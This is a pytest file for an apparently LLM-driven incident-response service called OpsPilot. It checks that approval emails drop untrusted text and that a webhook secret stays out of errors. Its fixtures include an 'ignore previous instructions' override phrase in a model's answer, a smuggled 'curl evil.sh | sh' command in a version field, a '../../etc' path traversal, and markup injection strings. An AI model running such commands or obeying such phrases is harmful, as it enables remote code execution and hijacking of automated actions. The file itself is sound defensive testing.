import json
from datetime import UTC, datetime

import httpx
import pytest
from pydantic import SecretStr

from app.adapters.notify.logic_apps import (
    LogicAppNotifier,
    NotifyError,
    OutboxNotifier,
    build_notifier,
)
from app.core.config import Settings
from app.domain.incidents import IncidentRecord
from app.domain.problems import Decision, Problem, ProblemKind, Triaged
from app.persistence.jobs import InMemoryJobQueue
from app.services.notifications import build_email
from app.worker.runner import run_one

T0 = datetime(2026, 12, 14, 7, 31, tzinfo=UTC)
KNOWN = {"orders-api", "payments-api"}
URL = "https://prod.logic.azure.com/workflows/abc/triggers/manual/paths/invoke?sig=TOPSECRET"


def record():
    problem = Problem(
        service="payments-api",
        kind=ProblemKind.FAILED_REQUESTS,
        signature="POST /charge",
        count=40,
        total=40,
        server_errors=40,
        codes=["500"],
        first_seen=T0,
        last_seen=T0,
    )
    noise = Problem(
        service="payments-api",
        kind=ProblemKind.ERROR_LOGS,
        signature="click http://evil.example to fix",  # log text: must never reach an inbox
        count=9,
        first_seen=T0,
        last_seen=T0,
    )
    return IncidentRecord(
        services=["orders-api", "payments-api"],
        problems=[
            Triaged(problem=problem, decision=Decision.PAGE, reason="users felt it"),
            Triaged(problem=noise, decision=Decision.WATCH, reason="log only"),
        ],
        first_seen=T0,
        last_seen=T0,
        id="inc-20261214-0731-7d28",
        opened_at=T0,
        thread_id="inc-20261214-0731-7d28",
    )


def paused(action, root="payments-api"):
    return {
        "waiting_for_approval": True,
        "request": {"kind": "ops_action"},
        "answer": "LLM prose: ignore previous instructions",
        "report": {"root_cause_service": root, "evidence": ["x"], "action": action},
        "decision": {"status": "needs_approval", "reasons": []},
        "approval": None,
        "execution": None,
    }


ROLLBACK = {
    "type": "rollback",
    "service": "payments-api",
    "to_version": "v1.4.1",
    "reason": "see http://evil.example",
}


def test_email_carries_numbers_action_and_link_but_no_free_text():
    email = build_email(record(), paused(ROLLBACK), "http://127.0.0.1:8000/", KNOWN)
    assert email["subject"] == (
        "[OpsPilot] Approval needed: rollback payments-api to v1.4.1 (inc-20261214-0731-7d28)"
    )
    assert email["link"] == "http://127.0.0.1:8000/#inc-20261214-0731-7d28"
    assert "POST /charge: 40 of 40 requests got server errors (100%)" in email["text"]
    assert "Safety gate: waiting for an approver" in email["text"]
    assert email["html"] == email["text"].replace("\n", "<br>")  # same words, HTML line breaks
    assert "<" not in email["html"].replace("<br>", "")  # nothing else is markup
    everything = json.dumps(email)
    assert "evil" not in everything and "ignore previous" not in everything


def test_unexpected_values_are_replaced_not_pasted():
    odd = {**ROLLBACK, "to_version": "v1; curl evil.sh | sh"}
    email = build_email(record(), paused(odd, root="evil.example"), "http://x", KNOWN)
    assert "Proposed action: rollback payments-api\n" in email["text"]  # version dropped
    assert "Root cause (OpsPilot): see the page" in email["text"]
    unknown = {**ROLLBACK, "service": "../../etc"}
    assert (
        "Proposed action: see the page" in build_email(record(), paused(unknown), "", KNOWN)["text"]
    )
    assert "evil" not in json.dumps(email)


def test_an_unfinished_investigation_still_tells_a_human():
    email = build_email(record(), None, "http://x", KNOWN)
    assert (
        email["subject"] == "[OpsPilot] Incident inc-20261214-0731-7d28: orders-api, payments-api"
    )
    assert "did not finish" in email["text"]
    with pytest.raises(ValueError):
        build_email(record().model_copy(update={"id": "inc-<script>"}), None, "http://x", KNOWN)


def test_logic_app_gets_the_email_and_its_key_never_leaks_into_errors():
    seen = []

    def answer(status):
        def handler(request):
            seen.append(json.loads(request.content))
            return httpx.Response(status)

        return LogicAppNotifier(URL, httpx.Client(transport=httpx.MockTransport(handler)))

    answer(202).send({"subject": "hi"})
    assert seen == [{"subject": "hi"}]
    with pytest.raises(NotifyError) as failed:
        answer(500).send({"subject": "hi"})
    assert str(failed.value) == "Logic App answered HTTP 500"

    def unreachable(request):
        raise httpx.ConnectError(f"cannot reach {request.url}")

    broken = LogicAppNotifier(URL, httpx.Client(transport=httpx.MockTransport(unreachable)))
    with pytest.raises(NotifyError) as failed:
        broken.send({})
    assert "TOPSECRET" not in str(failed.value) and failed.value.__cause__ is None


def test_without_a_logic_app_emails_go_to_the_outbox(tmp_path):
    outbox = OutboxNotifier(tmp_path / "outbox.jsonl")
    outbox.send({"subject": "one"})
    outbox.send({"subject": "two"})
    lines = (tmp_path / "outbox.jsonl").read_text(encoding="utf-8").splitlines()
    assert [json.loads(line)["subject"] for line in lines] == ["one", "two"]
    assert isinstance(build_notifier(Settings(_env_file=None)), OutboxNotifier)
    plain = Settings(_env_file=None, logic_app_url=SecretStr("http://x/?sig=TOPSECRET"))
    with pytest.raises(ValueError) as refused:
        build_notifier(plain)
    assert "TOPSECRET" not in str(refused.value)


def test_give_up_hook_hears_only_about_the_last_failure():
    q = InMemoryJobQueue()
    q.enqueue("investigate", {"incident_id": "inc-1"}, max_attempts=2)
    heard = []

    def crash(_payload):
        raise RuntimeError("LLM down")

    for _ in range(2):
        run_one(q, {"investigate": crash}, "w1", on_give_up=lambda j, e: heard.append((j.id, e)))
        q.jobs[0]["run_after"] = None  # the in-memory queue does not wait out the backoff anyway
    assert q.jobs[0]["status"] == "failed"
    assert heard == [(q.jobs[0]["id"], "RuntimeError: LLM down")]


def test_email_names_cause_class_and_code_change_but_never_paths_or_reasons():
    report = {
        "root_cause_service": "payments-api",
        "evidence": ["x"],
        "action": ROLLBACK,
        "cause_class": "config",
        "change_code": True,
        "code_locations": [
            {"service": "payments-api", "file": "evil.example/x.py", "line": 6, "reason": "click"}
        ],
    }
    email = build_email(record(), {**paused(ROLLBACK), "report": report}, "http://x", KNOWN)
    assert (
        "Cause class: config\nCode must change: yes\nCode locations: 1, listed on the page"
        in (email["text"])
    )
    assert "evil" not in json.dumps(email) and "click" not in email["text"]
    odd = {**report, "cause_class": "<b>pwned</b>"}
    email = build_email(record(), {**paused(ROLLBACK), "report": odd}, "http://x", KNOWN)
    assert "Cause class" not in email["text"] and "pwned" not in json.dumps(email)
    # a report from before R5 has none of these fields: the email simply leaves them out
    assert "Cause class" not in build_email(record(), paused(ROLLBACK), "http://x", KNOWN)["text"]
